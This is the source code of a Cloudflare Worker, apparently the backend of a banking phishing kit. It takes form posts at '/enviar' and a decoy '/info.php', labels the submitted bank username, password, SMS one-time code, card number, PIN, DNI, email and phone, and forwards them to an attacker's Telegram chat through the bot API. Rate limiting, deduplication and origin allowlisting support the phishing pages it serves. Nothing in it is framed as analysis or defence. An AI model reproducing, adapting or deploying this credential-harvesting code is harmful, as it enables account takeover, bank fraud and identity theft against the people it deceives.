const MAX_TEXT = 3800;
const MAX_BODY = 60000;
const LIMITE = 30;
const VENTANA = 600;

const ETIQUETAS = {
  usuario: "👤 Usuario",
  clave: "🔑 Clave",
  codigo_sms: "📩 Código SMS",
  email: "📧 Email",
  telefono: "📱 Teléfono",
  dni: "🪪 DNI",
  tarjeta: "💳 Tarjeta",
  pin: "🔢 PIN",
};

const ALIAS = {
  username: "usuario",
  user: "usuario",
  password: "clave",
  pass: "clave",
  codigo: "codigo_sms",
  sms: "codigo_sms",
  otp: "codigo_sms",
  mail: "email",
  correo: "email",
  tel: "telefono",
  celular: "telefono",
  documento: "dni",
};

const META = new Set([
  "pagina", "origen", "page", "url", "source", "step", "sessionId", "eventId", "completo",
]);

const esc = (v) =>
  String(v).replace(/[&<>]/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;" })[c]);

const json = (data, status = 200, extra = {}) =>
  new Response(JSON.stringify(data), {
    status,
    headers: {
      "Content-Type": "application/json; charset=utf-8",
      "Cache-Control": "no-store",
      ...extra,
    },
  });

function listaOrigenes(env) {
  return (env.ORIGENES_OK || "").split(",").map((s) => s.trim()).filter(Boolean);
}

function corsDe(lista, origen) {
  if (!lista.length) return {};
  const permitido = lista.includes("*") ? origen || "*" : lista.includes(origen) ? origen : "";
  if (!permitido) return {};
  return {
    "Access-Control-Allow-Origin": permitido,
    "Access-Control-Allow-Methods": "POST, OPTIONS",
    "Access-Control-Allow-Headers": "Content-Type",
    "Access-Control-Max-Age": "86400",
    Vary: "Origin",
  };
}

function etiquetaPagina(payload) {
  const explicita = payload.pagina || payload.origen || payload.page;
  if (explicita) return String(explicita).toUpperCase().slice(0, 40);
  try {
    const u = new URL(payload.url || "");
    return (u.hostname + u.pathname).slice(0, 60);
  } catch {
    return "SIN ETIQUETA";
  }
}

function normalizar(obj, out = {}, nivel = 0) {
  if (nivel > 6) return out;
  for (const [k, v] of Object.entries(obj || {})) {
    if (v === null || v === undefined || v === "") continue;
    if (typeof v === "object" && !Array.isArray(v)) {
      normalizar(v, out, nivel + 1);
      continue;
    }
    const key = ALIAS[k] || k;
    if (out[key] === undefined) out[key] = Array.isArray(v) ? v.join(", ") : v;
  }
  return out;
}

function recortar(texto, max) {
  if (texto.length <= max) return texto;
  let corte = texto.lastIndexOf("\n", max - 40);
  if (corte < max / 2) corte = max - 40;
  let t = texto.slice(0, corte);
  const abiertas = (t.match(/<code>/g) || []).length - (t.match(/<\/code>/g) || []).length;
  if (abiertas > 0) t += "</code>";
  return t + "\n…";
}

function armarTexto(payload) {
  const datos = {
    ...normalizar(payload.acumulado),
    ...normalizar(payload.fields),
  };
  const planos = normalizar(payload);
  for (const [k, v] of Object.entries(planos)) {
    if (!META.has(k)) datos[k] = v;
  }

  const meta = [];
  if (payload.source) meta.push(`🌐 ${esc(payload.source)}`);
  if (payload.step) meta.push(`➡️ ${esc(payload.step)}`);
  if (payload.completo === true || payload.completo === "true") meta.push("✅ completo");

  const lineas = [`🏦 <b>${esc(etiquetaPagina(payload))}</b>`];
  if (meta.length) lineas.push(meta.join(" · "));

  for (const [k, etiqueta] of Object.entries(ETIQUETAS)) {
    if (datos[k]) lineas.push(`${etiqueta}: <code>${esc(datos[k])}</code>`);
    delete datos[k];
  }
  for (const [k, v] of Object.entries(datos)) {
    if (META.has(k)) continue;
    lineas.push(`${esc(k)}: <code>${esc(v)}</code>`);
  }

  if (lineas.length <= 1 + meta.length) lineas.push("\n⚠️ Petición vacía");

  let texto = lineas.join("\n");
  if (payload.sessionId) texto += `\n\n🆔 ${esc(payload.sessionId)}`;
  return recortar(texto, MAX_TEXT);
}

function leerCredenciales(env) {
  const token = env.TG_TOKEN || env.TELEGRAM_BOT_TOKEN || env.BOT_TOKEN;
  const chatId = env.TG_CHAT_ID || env.TG_CHAT || env.TELEGRAM_CHAT_ID || env.CHAT_ID;
  return token && chatId
    ? { token: String(token).trim(), chatId: String(chatId).trim() }
    : null;
}

async function enviarTelegram(env, texto) {
  const res = await fetch(`https://api.telegram.org/bot${env.TG_TOKEN}/sendMessage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      chat_id: env.TG_CHAT_ID,
      text: texto,
      parse_mode: "HTML",
      disable_web_page_preview: true,
    }),
  });

  if (!res.ok) {
    console.error("Telegram", res.status, await res.text().catch(() => ""));
    return false;
  }
  return true;
}

async function leerDatos(request) {
  const ct = (request.headers.get("Content-Type") || "").toLowerCase();

  if (ct.includes("application/json")) {
    try {
      const crudo = await request.text();
      if (!crudo || crudo.length > MAX_BODY) return null;
      const data = JSON.parse(crudo);
      if (data === null || typeof data !== "object" || Array.isArray(data)) return null;
      return data;
    } catch {
      return null;
    }
  }

  try {
    const fd = await request.formData();
    const out = {};
    for (const [k, v] of fd.entries()) {
      if (typeof v === "string") out[k] = v.slice(0, 1000);
    }
    return Object.keys(out).length ? out : null;
  } catch {
    return null;
  }
}

async function dedupe(env, eventId) {
  if (!env.KV || !eventId) return false;
  const clave = `ev:${eventId}`;
  try {
    if (await env.KV.get(clave)) return true;
    await env.KV.put(clave, "1", { expirationTtl: 3600 });
  } catch (e) {
    console.error("KV", e);
  }
  return false;
}

async function rateLimit(env, ip) {
  if (!env.KV || !ip) return false;
  const clave = `rl:${ip}`;
  try {
    const n = parseInt((await env.KV.get(clave)) || "0", 10);
    if (n >= LIMITE) return true;
    await env.KV.put(clave, String(n + 1), { expirationTtl: VENTANA });
  } catch (e) {
    console.error("KV", e);
  }
  return false;
}

async function handleEnviar(request, env, cors) {
  const cred = leerCredenciales(env);
  if (!cred) return json({ ok: false, error: "Missing Telegram secrets" }, 500, cors);

  const ip = request.headers.get("CF-Connecting-IP") || "";
  if (await rateLimit(env, ip)) return json({ ok: false, error: "Too many requests" }, 429, cors);

  const data = await leerDatos(request);
  if (!data) return json({ ok: false, error: "Invalid body" }, 400, cors);

  if (await dedupe(env, data.eventId)) return json({ ok: true, duplicado: true }, 200, cors);

  const enviado = await enviarTelegram(
    { TG_TOKEN: cred.token, TG_CHAT_ID: cred.chatId },
    armarTexto(data)
  );

  return enviado
    ? json({ ok: true }, 200, cors)
    : json({ ok: false, error: "Telegram API error" }, 502, cors);
}

async function handleInfo(request, env, cors) {
  const cred = leerCredenciales(env);
  if (!cred) return json({ success: false, ok: false, motivo: "config" }, 500, cors);

  const ip = request.headers.get("CF-Connecting-IP") || "";
  if (await rateLimit(env, ip))
    return json({ success: false, ok: false, motivo: "limite" }, 429, cors);

  const data = await leerDatos(request);
  if (!data) return json({ success: false, ok: false, motivo: "datos" }, 400, cors);

  const username = String(data.username ?? "").trim();
  if (username.length > 200)
    return json({ success: false, ok: false, motivo: "username_formato" }, 400, cors);

  if (await dedupe(env, data.eventId)) {
    return json({ success: true, ok: true, username, duplicado: true }, 200, cors);
  }

  const enviado = await enviarTelegram(
    { TG_TOKEN: cred.token, TG_CHAT_ID: cred.chatId },
    armarTexto(data)
  );

  return enviado
    ? json({ success: true, ok: true, username }, 200, cors)
    : json({ success: false, ok: false, motivo: "telegram" }, 502, cors);
}

export default {
  async fetch(request, env) {
    const url = new URL(request.url);

    if (url.pathname !== "/enviar" && url.pathname !== "/info.php") {
      return env.ASSETS.fetch(request);
    }

    const lista = listaOrigenes(env);
    const origen = request.headers.get("Origin") || "";
    const cors = corsDe(lista, origen);

    if (request.method === "OPTIONS") {
      return new Response(null, { status: 204, headers: cors });
    }

    if (request.method !== "POST") {
      return json({ ok: false, error: "Method not allowed" }, 405, { ...cors, Allow: "POST" });
    }

    if (lista.length && origen && !lista.includes("*") && !lista.includes(origen)) {
      return json({ ok: false, error: "Origin not allowed" }, 403, cors);
    }

    if (url.pathname === "/enviar") return handleEnviar(request, env, cors);
    return handleInfo(request, env, cors);
  },
};
